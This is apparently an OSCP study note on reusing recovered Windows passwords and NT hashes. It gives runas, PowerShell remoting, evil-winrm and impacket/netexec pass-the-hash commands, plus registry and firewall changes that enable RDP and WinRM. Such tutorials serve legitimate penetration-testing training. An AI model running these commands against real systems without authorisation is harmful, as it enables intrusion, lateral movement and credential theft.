---
title: Remote access and credential reuse
description: Turn recovered Windows credentials or hashes into an interactive shell —
  enable RDP/WinRM, use PowerShell remoting, run as another user, or pass the hash.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - lateral-movement
  - winrm
  - rdp
---

# Remote access and credential reuse

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]] · creds from [[OSCP/05-Windows-Escalation/Credential-Harvesting|credential harvesting]]

Once you hold a stronger account's password or hash, log in as that identity for a clean interactive shell. Reuse the same secret across services and hosts.

## Run as another user (local)

```cmd
runas /user:<DOMAIN>\<USERNAME> cmd.exe          # prompts for the password
runas /savecred /user:Administrator cmd.exe       # reuse a credential saved in cmdkey /list
```

## PowerShell remoting (WinRM)

```powershell
$p = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential("<DOMAIN>\<USERNAME>", $p)
Enter-PSSession -ComputerName <RHOST> -Credential $c                     # interactive remote session
Invoke-Command -ComputerName <RHOST> -Credential $c -ScriptBlock {whoami}   # one-off remote command
```

From Kali, `evil-winrm -i <RHOST> -u <USER> -p <PASS>` (or `-H <NThash>` to pass the hash) gives the same shell.

## Pass the hash

```bash
impacket-psexec -hashes :<NThash> <DOMAIN>/<USER>@<RHOST>     # SYSTEM shell via service
impacket-wmiexec -hashes :<NThash> <DOMAIN>/<USER>@<RHOST>    # quieter, no service created
netexec smb <RHOST> -u <USER> -H <NThash>                    # validate the hash, then --sam / --lsa
```

## Enable RDP / WinRM (when you are admin)

If the service you want is disabled and you have admin rights, turn it on:

```powershell
# RDP
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=yes

# WinRM
winrm quickconfig
```

Then `xfreerdp /u:<USER> /p:<PASS> /v:<RHOST>` for RDP. Record any service you enable and disable it again during cleanup. Hash reuse and lateral movement across the domain continue in [[OSCP/06-Active-Directory/README|the AD phase]] and [[OSCP/07-Pivoting/Pivoting-and-Lateral-Movement|pivoting]].
